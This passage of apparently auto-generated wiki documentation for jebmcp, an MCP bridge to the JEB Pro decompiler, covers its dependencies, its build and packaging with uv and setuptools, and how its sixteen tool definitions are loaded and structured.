    MCP_PLUGIN --> JSONRPC
    JSONRPC --> ANALYSIS
```

**Diagram: JEB Pro Dependencies**

### Installation Requirements

The MCP.py plugin must be placed in JEB Pro's scripts directory:

**Installation path**: `$JEB_INSTALLATION_DIR/scripts/MCP.py`

As documented in: [README.md:16]()

### Jython Compatibility

The JEB plugin component (`MCP.py`) must be compatible with **Jython 2.7**, which imposes several constraints:

| Python 3 Feature | Jython 2.7 Compatibility | Workaround Used |
|------------------|-------------------------|-----------------|
| `print()` function | ❌ Not available | Use `print` statement |
| Type annotations | ❌ Not supported | Omit all type hints |
| f-strings | ❌ Not supported | Use `.format()` or `%` formatting |
| Modern async/await | ❌ Not supported | Use threading instead |
| `dict.get()` defaults | ✅ Supported | Can be used |

**Why Jython?** JEB Pro uses Jython as its scripting engine, which allows Python scripts to access Java APIs directly. This is fundamental to the plugin architecture and cannot be changed.

Sources: [README.md:16-22](), [jeb-mcp/src/jeb_mcp/MCP.py]()

---

## Development Environment

### Minimal Development Setup

For basic development work on the FastMCP server:

| Tool | Version | Purpose |
|------|---------|---------|
| Python | 3.11+ | Runtime for server.py |
| uv | Latest | Dependency and environment management |
| Git | Any | Source code management |

### Complete Development Setup

For full system development including the JEB plugin:

| Tool | Version | Purpose |
|------|---------|---------|
| Python | 3.11+ | FastMCP server development |
| uv | Latest | Dependency management |
| JEB Pro | Latest | Plugin development and testing |
| VS Code | Optional | Recommended IDE for client testing |
| Git | Any | Source code management |

```mermaid
graph LR
    subgraph "Developer Workstation"
        CODE["Source Code<br/>(Git clone)"]
        PYTHON["Python 3.11+"]
        UV["uv"]
        JEB["JEB Pro"]
    end
    
    subgraph "Development Tasks"
        EDIT_SERVER["Edit server.py"]
        EDIT_PLUGIN["Edit MCP.py"]
        TEST_LOCAL["Local Testing"]
        BUILD["Build Package"]
    end
    
    CODE --> EDIT_SERVER
    CODE --> EDIT_PLUGIN
    
    PYTHON -.->|"required for"| EDIT_SERVER
    UV -.->|"manages"| EDIT_SERVER
    JEB -.->|"required for"| EDIT_PLUGIN
    
    EDIT_SERVER --> TEST_LOCAL
    EDIT_PLUGIN --> TEST_LOCAL
    
    UV --> BUILD
```

**Diagram: Development Environment Setup**

Sources: [README.md:10-14]()

---

## Optional Dependencies

### VS Code and Extensions

While not strictly required, **VS Code** with AI assistant extensions is the typical deployment scenario:

| Extension | Purpose | Configuration |
|-----------|---------|---------------|
| RooCode | AI assistant with MCP support | `.roo/mcp.json` |
| Cline | AI assistant with MCP support | Workspace MCP settings |
| Cursor | AI-powered editor | Built-in MCP support |

All extensions use the same underlying `uv`-based launch mechanism.

Sources: [README.md:32-127]()

---

## Runtime Dependencies Summary

### FastMCP Server (server.py) Dependencies

```
Python >= 3.11
├── fastmcp >= 0.4.1 (MCP protocol implementation)
└── [Standard library only for JSON-RPC client]
```

**No additional runtime dependencies** beyond `fastmcp`. The JSON-RPC client in `server.py` uses only Python standard library modules (`urllib.request`, `json`).

### JEB Plugin (MCP.py) Dependencies

```
JEB Pro (Commercial)
├── Jython 2.7 (Embedded)
├── JEB Core APIs (Provided by JEB)
└── [No external packages - must be self-contained]
```

**The plugin has no external dependencies** because Jython 2.7 has limited package ecosystem support. All functionality uses JEB's provided APIs and Python 2.7 standard library.

Sources: [jeb-mcp/pyproject.toml:5-7](), [jeb-mcp/src/jeb_mcp/MCP.py]()

---

## Installation Verification

To verify all dependencies are correctly installed, check each component:

### Check Python Version

```bash
python --version  # Should show 3.11 or higher
```

### Check uv Installation

```bash
uv --version  # Should show installed version
```

### Check FastMCP Installation

```bash
cd jeb-mcp/src/jeb_mcp
uv run python -c "import fastmcp; print(fastmcp.__version__)"
# Should show 0.4.1 or higher
```

### Check JEB Pro Installation

1. Launch JEB Pro GUI
2. Navigate to `File → Scripts → Scripts selector...`
3. Verify `MCP.py` appears in the scripts list
4. Execute the script and verify console output:
   ```
   [MCP] Plugin loaded
   [MCP] Plugin running
   [MCP] Server started at http://127.0.0.1:16161
   ```

Sources: [README.md:16-22]()

---

## Dependency Management

### Lock File

The project uses `uv.lock` for dependency locking:

**Location**: `jeb-mcp/uv.lock`

This file is automatically generated by `uv` and ensures reproducible builds across different environments. It locks the exact versions of `fastmcp` and all transitive dependencies.

### Updating Dependencies

To update to newer versions of dependencies:

```bash
cd jeb-mcp
uv lock --upgrade
```

**Note**: Ensure compatibility with the minimum `fastmcp >= 0.4.1` requirement when upgrading.

Sources: [jeb-mcp/pyproject.toml](), [README.md:46]()

---

## Platform-Specific Considerations

### Operating System Support

| Platform | FastMCP Server | JEB Plugin | Notes |
|----------|---------------|------------|-------|
| **Windows** | ✅ Supported | ✅ Supported | Most common deployment |
| **macOS** | ✅ Supported | ✅ Supported | Full support |
| **Linux** | ✅ Supported | ✅ Supported | Full support |

All platforms require the same dependencies. JEB Pro is cross-platform and includes Jython on all operating systems.

### Network Requirements

The system requires **localhost network access**:
- FastMCP server connects to `127.0.0.1:16161`
- No internet connectivity required for operation
- Firewall must allow local loopback connections

Sources: [README.md:21]()

---

## Minimal System Requirements

For completeness, here are the minimal hardware requirements:

| Resource | Minimum | Recommended | Reason |
|----------|---------|-------------|--------|
| RAM | 2 GB | 8 GB+ | APK decompilation is memory-intensive |
| Disk Space | 500 MB | 2 GB+ | For JEB Pro, Python, and analyzed APKs |
| CPU | 2 cores | 4+ cores | Parallel decompilation benefits from multiple cores |

These are primarily driven by JEB Pro's requirements rather than jebmcp itself.

Sources: Architecture documentation

---

# Page: Building and Packaging

# Building and Packaging

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [jeb-mcp/pyproject.toml](jeb-mcp/pyproject.toml)

</details>



## Purpose and Scope

This document describes how to build and package the jebmcp FastMCP server component from source. It covers the build system configuration, creating distribution packages, version management, and installation procedures. 

For information about runtime dependencies and environment setup, see [Dependencies and Requirements](#6.2). For an overview of the source code organization, see [Project Structure](#6.1).

**Note**: This page documents building the **FastMCP server** component only. The JEB Pro plugin (`MCP.py`) does not require building—it is deployed by copying directly to JEB's scripts directory as described in [Installation and Setup](#2.1).

---

## Build System Overview

The jebmcp project uses modern Python packaging standards defined in [PEP 621](https://peps.python.org/pep-0621/) through a `pyproject.toml` configuration file with `setuptools` as the build backend.

### pyproject.toml Configuration

The build configuration is defined in [jeb-mcp/pyproject.toml:1-12]():

```toml
[project]
name = "jeb-mcp"
version = "2.0.0"
description = "MCP server integration for JEB Decompiler (Official API)"
dependencies = [
    "fastmcp>=0.4.1",
]
requires-python = ">=3.10"

[build-system]
requires = ["setuptools"]
build-backend = "setuptools.build_meta"
```

**Key Configuration Elements:**

| Field | Value | Purpose |
|-------|-------|---------|
| `name` | `"jeb-mcp"` | Package name for PyPI and import |
| `version` | `"2.0.0"` | Semantic version number |
| `requires-python` | `">=3.10"` | Minimum Python version constraint |
| `dependencies` | `["fastmcp>=0.4.1"]` | Runtime dependency on fastmcp library |
| `build-backend` | `"setuptools.build_meta"` | Uses setuptools for building |

### Build Backend: setuptools

The project uses `setuptools` as its build backend through the PEP 517 interface. This provides:

- **Automatic package discovery**: setuptools locates Python packages under `src/` directory
- **Entry point generation**: Creates console scripts if defined
- **Wheel and sdist creation**: Produces distributable formats
- **Development mode installation**: Enables `pip install -e` for development

```mermaid
graph TB
    subgraph "Build Configuration"
        PYPROJECT["pyproject.toml<br/>[build-system]"]
        META["setuptools.build_meta"]
    end
    
    subgraph "Build Tools"
        UV["uv (package manager)"]
        PIP["pip"]
        BUILD["build module"]
    end
    
    subgraph "Build Process"
        SETUP["setuptools backend"]
        DISCOVER["Package discovery<br/>src/jeb_mcp/"]
        METADATA["Extract metadata<br/>[project] section"]
    end
    
    subgraph "Build Outputs"
        WHEEL["jeb_mcp-2.0.0-py3-none-any.whl"]
        SDIST["jeb-mcp-2.0.0.tar.gz"]
    end
    
    PYPROJECT -->|"specifies"| META
    UV -->|"invokes"| SETUP
    PIP -->|"invokes"| SETUP
    BUILD -->|"invokes"| SETUP
    
    META -->|"implements"| SETUP
    
    SETUP --> DISCOVER
    SETUP --> METADATA
    
    DISCOVER --> WHEEL
    DISCOVER --> SDIST
    METADATA --> WHEEL
    METADATA --> SDIST
```

**Diagram: Build System Architecture**

Sources: [jeb-mcp/pyproject.toml:10-12]()

---

## Building from Source

### Prerequisites

Before building, ensure you have:

1. **Python 3.10 or later** installed
2. **uv package manager** (recommended) or standard `pip`
3. **Git** (if cloning from repository)

See [Dependencies and Requirements](#6.2) for detailed installation instructions.

### Development Installation

For active development, install the package in **editable mode** so that source code changes are immediately reflected without reinstalling:

```bash
# Navigate to repository root
cd jebmcp

# Install in editable mode with uv (recommended)
uv pip install -e jeb-mcp/

# Alternative: using standard pip
pip install -e jeb-mcp/
```

**Editable Mode Behavior:**
- Creates a `.egg-link` file pointing to source directory
- `import jeb_mcp` resolves to `src/jeb_mcp/` in your working directory
- Code changes take effect immediately (no reinstall needed)
- Useful for testing changes while developing

### Creating Distribution Packages

To create distributable packages (wheel and source distribution):

```bash
# Using uv (recommended)
cd jeb-mcp/
uv build

# Alternative: using python -m build
python -m build jeb-mcp/
```

This produces two files in the `jeb-mcp/dist/` directory:

1. **Wheel** (`.whl`): `jeb_mcp-2.0.0-py3-none-any.whl`
   - Binary distribution format
   - Fast installation
   - Preferred for end users

2. **Source Distribution** (`.tar.gz`): `jeb-mcp-2.0.0.tar.gz`
   - Contains source code and pyproject.toml
   - Can be built on any platform
   - Required for PyPI uploads

```mermaid
graph LR
    subgraph "Source Tree"
        SRC["src/jeb_mcp/<br/>server.py<br/>server_generated.py"]
        PYPROJ["pyproject.toml"]
    end
    
    subgraph "Build Process"
        CMD["uv build"]
        SETUPTOOLS["setuptools.build_meta"]
        COLLECT["Collect package files"]
        GENMETA["Generate METADATA"]
    end
    
    subgraph "Distribution Outputs"
        WHEEL["jeb_mcp-2.0.0-py3-none-any.whl<br/>(binary dist)"]
        SDIST["jeb-mcp-2.0.0.tar.gz<br/>(source dist)"]
    end
    
    SRC --> COLLECT
    PYPROJ --> GENMETA
    
    CMD --> SETUPTOOLS
    SETUPTOOLS --> COLLECT
    SETUPTOOLS --> GENMETA
    
    COLLECT --> WHEEL
    COLLECT --> SDIST
    GENMETA --> WHEEL
    GENMETA --> SDIST
```

**Diagram: Distribution Creation Process**

### Installation from Distribution

To install a built distribution:

```bash
# Install from wheel (fast)
uv pip install dist/jeb_mcp-2.0.0-py3-none-any.whl

# Install from source distribution (slower)
uv pip install dist/jeb-mcp-2.0.0.tar.gz

# Install from local directory
uv pip install jeb-mcp/
```

Sources: [jeb-mcp/pyproject.toml:1-8]()

---

## Package Contents and Structure

### Source Layout

The package follows the `src` layout convention, which is considered best practice for Python packages:

```
jeb-mcp/
├── pyproject.toml          # Build configuration
├── src/
│   └── jeb_mcp/            # Package namespace
│       ├── __init__.py     # Package marker (may be empty)
│       ├── server.py       # FastMCP server implementation
│       └── server_generated.py  # Generated MCP tools
└── dist/                   # Build outputs (created by build process)
```

**Package Discovery:**

setuptools automatically discovers the `jeb_mcp` package under `src/` because:
1. The directory contains an `__init__.py` file
2. It is located under a `src/` directory (conventional pattern)
3. No explicit `packages=` configuration needed in `pyproject.toml`

### What Gets Included

When building distributions, the following are included:

**Included in Wheel:**
- All `.py` files in `src/jeb_mcp/`
- `server.py` - FastMCP server entry point
- `server_generated.py` - MCP tool definitions
- Package metadata (name, version, dependencies)
- Python bytecode (`.pyc`) may be included

**Excluded from Distributions:**
- `MCP.py` - JEB plugin (distributed separately, not part of pip package)
- Test files (if any)
- Documentation and examples
- `.git` directory and version control files

```mermaid
graph TB
    subgraph "Source Repository"
        SRC_PKG["src/jeb_mcp/<br/>Python package"]
        JEB_PLUGIN["MCP.py<br/>(JEB plugin)"]
        CONFIGS["Config examples<br/>.roo/mcp.json"]
        README["README.md"]
    end
    
    subgraph "Distribution Package"
        WHEEL_PKG["site-packages/jeb_mcp/<br/>Installed Python package"]
        WHEEL_META["Metadata:<br/>name, version, deps"]
    end
    
    subgraph "Separate Deployment"
        JEB_DEPLOY["JEB scripts directory<br/>Manual copy"]
    end
    
    SRC_PKG -->|"included in"| WHEEL_PKG
    SRC_PKG -->|"generates"| WHEEL_META
    
    JEB_PLUGIN -.->|"NOT in pip package"| JEB_DEPLOY
    CONFIGS -.->|"documentation only"| README
    
    note1["Note: MCP.py must be<br/>deployed separately<br/>to JEB Pro"]
    JEB_PLUGIN --- note1
```

**Diagram: Package Contents vs. Separate Components**

Sources: [jeb-mcp/pyproject.toml:1-8]()

---

## Version Management

### Current Version

The package version is defined in [jeb-mcp/pyproject.toml:3]():

```toml
version = "2.0.0"
```

This follows [Semantic Versioning](https://semver.org/):
- **Major version** (2): Breaking changes or major new features
- **Minor version** (0): Backward-compatible new features
- **Patch version** (0): Backward-compatible bug fixes

### Updating the Version

To release a new version:

1. **Edit pyproject.toml:**
   ```toml
   version = "2.1.0"  # New version number
   ```

2. **Rebuild distributions:**
   ```bash
   cd jeb-mcp/
   uv build
   ```

3. **Verify new version in output:**
   ```bash
   ls dist/
   # Should show: jeb_mcp-2.1.0-py3-none-any.whl
   #              jeb-mcp-2.1.0.tar.gz
   ```

### Version Constraints

The `pyproject.toml` specifies version constraints for dependencies:

| Constraint | Example | Meaning |
|------------|---------|---------|
| `>=X.Y.Z` | `fastmcp>=0.4.1` | Minimum version (inclusive) |
| `>=X.Y` | `>=3.10` | Minimum major.minor version |
| `~=X.Y.Z` | `~=0.4.1` | Compatible release (~= 0.4.1 means >=0.4.1, <0.5.0) |
| `==X.Y.Z` | `==2.0.0` | Exact version pin |

**Current Constraints:**
- `fastmcp>=0.4.1` - Allows any fastmcp version 0.4.1 or newer
- `requires-python = ">=3.10"` - Requires Python 3.10 or newer

Sources: [jeb-mcp/pyproject.toml:3-8]()

---

## Build Process Details

### Standard Build Flow

When running `uv build` or `python -m build`, the following sequence occurs:

1. **Parse pyproject.toml**: Extract build system requirements
2. **Install build dependencies**: `setuptools` is installed if not present
3. **Invoke build backend**: Call `setuptools.build_meta` hooks
4. **Package discovery**: Find `jeb_mcp` package in `src/`
5. **Generate metadata**: Create METADATA file from `[project]` section
6. **Create wheel**: Package Python files into `.whl` archive
7. **Create sdist**: Package source files into `.tar.gz` archive

### Build System Interface (PEP 517)

The build system interface is defined in [jeb-mcp/pyproject.toml:10-12]():

```toml
[build-system]
requires = ["setuptools"]
build-backend = "setuptools.build_meta"
```

This declares:
- **`requires`**: Build-time dependencies needed to build the package
- **`build-backend`**: Python module that implements the build interface

```mermaid
sequenceDiagram
    participant UV as "uv build"
    participant PEP517 as "PEP 517 Frontend"
    participant SETUPTOOLS as "setuptools.build_meta"
    participant FS as "File System"
    
    UV->>PEP517: "Request build"
    PEP517->>FS: "Read pyproject.toml"
    FS-->>PEP517: "build-backend = setuptools.build_meta"
    
    PEP517->>SETUPTOOLS: "get_requires_for_build_wheel()"
    SETUPTOOLS-->>PEP517: "[]"
    
    PEP517->>SETUPTOOLS: "build_wheel(wheel_directory)"
    SETUPTOOLS->>FS: "Discover src/jeb_mcp/"
    FS-->>SETUPTOOLS: "Package contents"
    
    SETUPTOOLS->>FS: "Write jeb_mcp-2.0.0-py3-none-any.whl"
    SETUPTOOLS-->>PEP517: "Wheel filename"
    
    PEP517->>SETUPTOOLS: "build_sdist(sdist_directory)"
    SETUPTOOLS->>FS: "Collect source files"
    SETUPTOOLS->>FS: "Write jeb-mcp-2.0.0.tar.gz"
    SETUPTOOLS-->>PEP517: "Sdist filename"
    
    PEP517-->>UV: "Build complete"
```

**Diagram: PEP 517 Build Interface Interaction**

Sources: [jeb-mcp/pyproject.toml:10-12]()

---

## Integration with uv Package Manager

### Why uv?

The jebmcp project uses `uv` as the recommended package manager for several reasons:

1. **Fast dependency resolution**: Written in Rust, significantly faster than pip
2. **Reproducible builds**: Better lock file support
3. **Modern Python tooling**: Aligns with current best practices
4. **Client compatibility**: Both RooCode and Cline configurations use `uv run` (see [RooCode Configuration](#5.1) and [Cline Configuration](#5.2))

### uv Commands for Development

| Command | Purpose | Example |
|---------|---------|---------|
| `uv pip install -e .` | Install in editable mode | Development setup |
| `uv build` | Build wheel and sdist | Create distributions |
| `uv pip install <package>` | Install from PyPI or local | Install dependencies |
| `uv run server.py` | Run script in virtual env | Start FastMCP server |

### Client Integration

The client configuration files reference the package through `uv`:

**RooCode (`.roo/mcp.json`):**
```json
{
  "mcpServers": {
    "jeb-mcp": {
      "command": "uv",
      "args": [
        "--directory",
        "jeb-mcp/src/jeb_mcp",
        "run",
        "server.py"
      ]
    }
  }
}
```

This command:
1. Uses `uv` to manage the Python environment
2. Sets working directory to `jeb-mcp/src/jeb_mcp`
3. Runs `server.py` with proper dependencies

Sources: [jeb-mcp/pyproject.toml:1-12]()

---

## Troubleshooting Build Issues

### Common Build Problems

**Problem: "No module named 'setuptools'"**
- **Cause**: Build backend not installed
- **Solution**: `uv pip install setuptools` or use `uv build` which handles this automatically

**Problem: "Package would be empty"**
- **Cause**: No `__init__.py` in package directory
- **Solution**: Ensure `src/jeb_mcp/__init__.py` exists (can be empty)

**Problem: "Version conflict with fastmcp"**
- **Cause**: Installed fastmcp version < 0.4.1
- **Solution**: `uv pip install --upgrade 'fastmcp>=0.4.1'`

**Problem: "Build outputs in wrong location"**
- **Cause**: Running build from wrong directory
- **Solution**: Always run `uv build` from the directory containing `pyproject.toml`

### Verifying Build Outputs

After building, verify the package contents:

```bash
# List contents of wheel
unzip -l dist/jeb_mcp-2.0.0-py3-none-any.whl

# Expected contents:
# - jeb_mcp/__init__.py
# - jeb_mcp/server.py
# - jeb_mcp/server_generated.py
# - jeb_mcp-2.0.0.dist-info/METADATA
# - jeb_mcp-2.0.0.dist-info/WHEEL
```

### Build Cache Cleanup

To ensure a clean build:

```bash
# Remove old distributions
rm -rf jeb-mcp/dist/

# Remove build artifacts (if present)
rm -rf jeb-mcp/build/
rm -rf jeb-mcp/*.egg-info/

# Rebuild
cd jeb-mcp/
uv build
```

Sources: [jeb-mcp/pyproject.toml:1-12]()

---

## Summary

The jebmcp build system uses modern Python packaging standards with the following characteristics:

| Aspect | Implementation |
|--------|----------------|
| Configuration | `pyproject.toml` (PEP 621) |
| Build backend | `setuptools` via PEP 517 |
| Package layout | `src/` layout (best practice) |
| Version management | Manual in `pyproject.toml` |
| Distribution formats | Wheel (`.whl`) and source (`.tar.gz`) |
| Recommended tool | `uv` package manager |
| Python requirement | `>=3.10` |
| Dependencies | `fastmcp>=0.4.1` |

**Key Takeaways:**

1. **Simple configuration**: Single `pyproject.toml` file defines everything
2. **Standard tools**: Uses setuptools (no custom build scripts)
3. **Development-friendly**: Editable installation for active development
4. **Client-compatible**: Works with uv-based client configurations

For information about extending the API or modifying the generated tools, see [Code Generation](#6.4).

Sources: [jeb-mcp/pyproject.toml:1-12]()

---

# Page: Code Generation

# Code Generation

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [jeb-mcp/src/jeb_mcp/server.py](jeb-mcp/src/jeb_mcp/server.py)
- [jeb-mcp/src/jeb_mcp/server_generated.py](jeb-mcp/src/jeb_mcp/server_generated.py)

</details>



## Purpose and Scope

This document explains the code generation architecture in jebmcp, focusing on how the `server_generated.py` file defines the 16 MCP tools that form the public API surface. This page covers the structure of the generated code, the dynamic loading mechanism, and the patterns used to define tools.

For information about the overall server architecture and how these tools are invoked, see [Server Architecture](#3.1). For the complete API reference of individual tools, see [API Reference](#4).

## Overview of server_generated.py

The file [jeb-mcp/src/jeb_mcp/server_generated.py:1-303]() serves as the primary API definition for the jebmcp system. Despite the comment indicating it is "automatically generated" [jeb-mcp/src/jeb_mcp/server_generated.py:1](), the current codebase does not include a generator script. The file defines 16 tools using the FastMCP framework's `@mcp.tool()` decorator pattern.

**Key Characteristics:**

| Aspect | Details |
|--------|---------|
| **Total Tools** | 16 MCP tools |
| **Decorator** | `@mcp.tool()` from FastMCP library |
| **Pattern** | Each tool wraps a `make_jsonrpc_request()` call |
| **Architecture Source** | Based on ida-pro-mcp project (MIT License) [jeb-mcp/src/jeb_mcp/server_generated.py:2]() |
| **Type Safety** | Uses Python type hints with `Annotated` types |
| **Modification Policy** | Marked as "do not modify" [jeb-mcp/src/jeb_mcp/server_generated.py:1]() |

**Sources:** [jeb-mcp/src/jeb_mcp/server_generated.py:1-303]()

## Dynamic Loading Architecture

The `server.py` module uses dynamic code execution to load the generated tools at runtime. This approach allows the tool definitions to be maintained separately while still integrating with the FastMCP server instance.

```mermaid
graph TB
    subgraph "server.py Module Initialization"
        INIT["Module Load"]
        PATHS["Define Paths<br/>(lines 71-73)"]
        GEN_FUNC["generate() Function<br/>(lines 76-79)"]
        EXEC["exec(compile(code))"]
        CALL["generate() Call<br/>(line 82)"]
    end
    
    subgraph "server_generated.py"
        FILE["Read File Content"]
        TOOLS["16 @mcp.tool() Definitions"]
        DECORATORS["Register with mcp instance"]
    end
    
    subgraph "Runtime State"
        MCP_INSTANCE["FastMCP Instance<br/>'mcp' variable"]
        REGISTRY["Tool Registry"]
    end
    
    INIT --> PATHS
    PATHS --> GEN_FUNC
    GEN_FUNC --> CALL
    CALL --> FILE
    FILE --> EXEC
    EXEC --> TOOLS
    TOOLS --> DECORATORS
    DECORATORS --> REGISTRY
    
    MCP_INSTANCE --> REGISTRY
```

**Sources:** [jeb-mcp/src/jeb_mcp/server.py:71-82]()

### Loading Mechanism Details

The `generate()` function implements the dynamic loading:

**File Path Resolution** [jeb-mcp/src/jeb_mcp/server.py:71-73]()
- `SCRIPT_DIR`: Directory containing server.py
- `JEB_PLUGIN_PY`: Path to MCP.py plugin (referenced but not used in generation)
- `GENERATED_PY`: Path to server_generated.py

**Dynamic Execution** [jeb-mcp/src/jeb_mcp/server.py:76-79]()
```python
def generate():
    with open(GENERATED_PY, "r", encoding="utf8") as f:
        code = f.read()
        exec(compile(code, GENERATED_PY, "exec"))
```

The `exec()` call executes the code in the current module's namespace, which means:
1. The `mcp` instance defined at [jeb-mcp/src/jeb_mcp/server.py:10]() is available
2. The `make_jsonrpc_request` function [jeb-mcp/src/jeb_mcp/server.py:15-54]() is accessible
3. Each `@mcp.tool()` decorator automatically registers the tool

**Sources:** [jeb-mcp/src/jeb_mcp/server.py:76-82]()

## Tool Definition Pattern

Each tool in `server_generated.py` follows a consistent three-layer pattern that bridges the MCP protocol to JEB's JSON-RPC interface.

```mermaid
graph LR
    subgraph "Tool Definition Layers"
        DECORATOR["@mcp.tool() Decorator"]
        FUNC_SIG["Function Signature<br/>with Annotated Types"]
        DOCSTRING["Docstring<br/>with Parameter Docs"]
        WRAPPER["make_jsonrpc_request()<br/>Call"]
    end
    
    subgraph "Example: get_method_decompiled_code"
        DEC["@mcp.tool()"]
        SIG["def get_method_decompiled_code(<br/>  filepath: Annotated[str, ...],<br/>  method_signature: Annotated[str, ...]<br/>) -> str:"]
        DOC["Triple-quoted docstring"]
        CALL["return make_jsonrpc_request(<br/>  'get_method_decompiled_code',<br/>  filepath,<br/>  method_signature<br/>)"]
    end
    
    DECORATOR --> DEC
    FUNC_SIG --> SIG
    DOCSTRING --> DOC
    WRAPPER --> CALL
```

**Sources:** [jeb-mcp/src/jeb_mcp/server_generated.py:8-303]()

### Type Annotation Strategy

The generated code uses Python's `Annotated` type to provide rich metadata for LLM consumption:

**Pattern:** [jeb-mcp/src/jeb_mcp/server_generated.py:3-5]()
```python
from typing import Annotated, TypeVar

T = TypeVar("T")
```

**Usage Example:** [jeb-mcp/src/jeb_mcp/server_generated.py:72-78]()
```python
def get_method_decompiled_code(
    filepath: Annotated[str, "full apk file path."],
    method_signature: Annotated[
        str,
        "the method_signature needs to be a fully-qualified signature e.g. Lcom/abc/Foo;->bar(I[JLjava/Lang/String;)V",
    ],
) -> str:
```

The `Annotated` type provides:
- **Base Type:** The actual Python type (e.g., `str`, `int`, `list[str]`)
- **Description:** Human-readable explanation for LLM tool selection
- **Format Hints:** Examples of expected input formats

**Note:** The `TypeVar` T is defined [jeb-mcp/src/jeb_mcp/server_generated.py:5]() but never used in the current implementation.

**Sources:** [jeb-mcp/src/jeb_mcp/server_generated.py:3-78]()

### Docstring Structure

Each tool includes comprehensive documentation following a consistent pattern:

**Basic Tools** (e.g., ping) [jeb-mcp/src/jeb_mcp/server_generated.py:8-11]()
- Single-line description of purpose

**Complex Tools** (e.g., get_method_decompiled_code) [jeb-mcp/src/jeb_mcp/server_generated.py:79-93]()
- Purpose statement
- Signature format explanation
- Parameter documentation with `@param` tags
- Return value documentation

**Example from get_class_decompiled_code:** [jeb-mcp/src/jeb_mcp/server_generated.py:103-117]()
```python
"""Get the decompiled code of the given class in the APK file, the passed in class_signature needs to be a fully-qualified signature
Dex units use Java-style internal addresses to identify items:

- package: Lcom/abc/
- type: Lcom/abc/Foo;
- method: Lcom/abc/Foo;->bar(I[JLjava/Lang/String;)V
- field: Lcom/abc/Foo;->flag1:Z

@param: filepath: The path to the APK file
@param: class_signature: The fully-qualified signature of the class to decompile, e.g. Lcom/abc/Foo;
the passed in filepath needs to be a fully-qualified absolute path
"""
```

This documentation serves dual purposes:
1. **MCP Tool Description:** The FastMCP framework exposes this to LLM clients
2. **Developer Reference:** Explains signature formats and requirements

**Sources:** [jeb-mcp/src/jeb_mcp/server_generated.py:79-117]()

## Tool Categories and Organization

The 16 tools are organized into logical categories, each serving specific reverse engineering workflows:

```mermaid
graph TB
    subgraph "Connectivity (2 tools)"
        PING["ping()<br/>line 8"]
        CHECK["check_connection()<br/>(in server.py)"]
    end
    
    subgraph "Manifest Analysis (4 tools)"
        MANIFEST["get_manifest()<br/>line 14"]
        ALL_ACT["get_all_exported_activities()<br/>line 20"]
        COUNT_ACT["get_exported_activities_count()<br/>line 36"]
        IDX_ACT["get_an_exported_activity_by_index()<br/>line 52"]
    end
    
    subgraph "Decompilation (2 tools)"
        METHOD_CODE["get_method_decompiled_code()<br/>line 71"]
        CLASS_CODE["get_class_decompiled_code()<br/>line 96"]
    end
    
    subgraph "Code Analysis (2 tools)"
        CALLERS["get_method_callers()<br/>line 120"]
        OVERRIDES["get_method_overrides()<br/>line 137"]
    end
    
    subgraph "Class Introspection (4 tools)"
        SUPER["get_superclass()<br/>line 154"]
        IFACES["get_interfaces()<br/>line 168"]
        METHODS["get_class_methods()<br/>line 182"]
        FIELDS["get_class_fields()<br/>line 196"]
    end
    
    subgraph "Refactoring (3 tools)"
        REN_CLASS["rename_class_name()<br/>line 210"]
        REN_METHOD["rename_method_name()<br/>line 236"]
        REN_FIELD["rename_class_field()<br/>line 271"]
    end
```

**Sources:** [jeb-mcp/src/jeb_mcp/server_generated.py:8-303]()

## JSON-RPC Mapping Pattern

Every tool follows an identical mapping pattern from MCP to JSON-RPC:

**Pattern Structure:**
1. **MCP Tool Name:** Python function name (e.g., `get_method_decompiled_code`)
2. **JSON-RPC Method:** Identical string passed to `make_jsonrpc_request()`
3. **Parameter Forwarding:** All function parameters forwarded in order

**Simple Example:** [jeb-mcp/src/jeb_mcp/server_generated.py:8-11]()
```python
@mcp.tool()
def ping() -> str:
    """Do a simple ping to check server is alive and running"""
    return make_jsonrpc_request("ping")
```

**Complex Example:** [jeb-mcp/src/jeb_mcp/server_generated.py:236-268]()
```python
@mcp.tool()
def rename_method_name(
    filepath: Annotated[str, "full apk file path"],
    class_signature: Annotated[str, "fully-qualified signature of the class, e.g. Lcom/abc/Foo;"],
    method_signature: Annotated[str, "the method_signature needs to be a fully-qualified signature e.g. Lcom/abc/Foo;->bar(I[JLjava/Lang/String;)V"],
    new_method_name: Annotated[str, "the new name for java method name without parameters, e.g. 'myNewMethod'"],
):
    """rename the given class method in the APK file..."""
    return make_jsonrpc_request(
        "rename_method_name",
        filepath,
        class_signature,
        method_signature,
        new_method_name,
    )
```

This 1:1 mapping ensures:
- **Consistency:** MCP tool names match JSON-RPC method names exactly
- **Transparency:** No transformation logic obscures the mapping
- **Maintainability:** Changes to one layer require corresponding changes to the other

**Sources:** [jeb-mcp/src/jeb_mcp/server_generated.py:8-303]()

## Return Type Patterns

The generated tools use specific return type patterns based on the operation category:

| Return Type | Usage | Examples |
|-------------|-------|----------|
| `str` | Single value results, text content | `ping()`, `get_manifest()`, `get_method_decompiled_code()` |
| `int` | Numeric counts | `get_exported_activities_count()` |
| `list[str]` | Multiple string results | `get_all_exported_activities()`, `get_class_methods()`, `get_superclass()` |
| `list[(str, str)]` | Paired results (likely tuples) | `get_method_callers()`, `get_method_overrides()` |
| No annotation | Mutation operations | `rename_class_name()`, `rename_method_name()`, `rename_class_field()` |

**Note:** The `list[(str, str)]` syntax at [jeb-mcp/src/jeb_mcp/server_generated.py:127]() and [jeb-mcp/src/jeb_mcp/server_generated.py:144]() is non-standard Python typing. Modern Python would use `list[tuple[str, str]]`. This may be a remnant from the ida-pro-mcp architecture or a typo.

**Sources:** [jeb-mcp/src/jeb_mcp/server_generated.py:9-302]()

## Modifying the Generated Code

While the file is marked "do not modify", developers may need to make changes in certain scenarios:

### When to Modify

**Valid Reasons:**
1. **Adding New Tools:** Exposing additional JEB functionality
2. **Changing Signatures:** Updating parameter types or return values
3. **Improving Documentation:** Enhancing docstrings for better LLM understanding
4. **Fixing Type Annotations:** Correcting issues like `list[(str, str)]`

**Invalid Reasons:**
1. **Business Logic:** Tool definitions should only wrap JSON-RPC calls
2. **Data Transformation:** Transformations belong in MCP.py plugin
3. **Error Handling:** Handled by `make_jsonrpc_request()` in server.py

### Modification Workflow

```mermaid
graph TB
    MODIFY["Modify server_generated.py"]
    UPDATE_PLUGIN["Update MCP.py JSON-RPC handler<br/>if adding new methods"]
    TEST_LOCAL["Test with local FastMCP server"]
    TEST_CLIENT["Test with RooCode/Cline"]
    COMMIT["Commit changes"]
    
    MODIFY --> UPDATE_PLUGIN
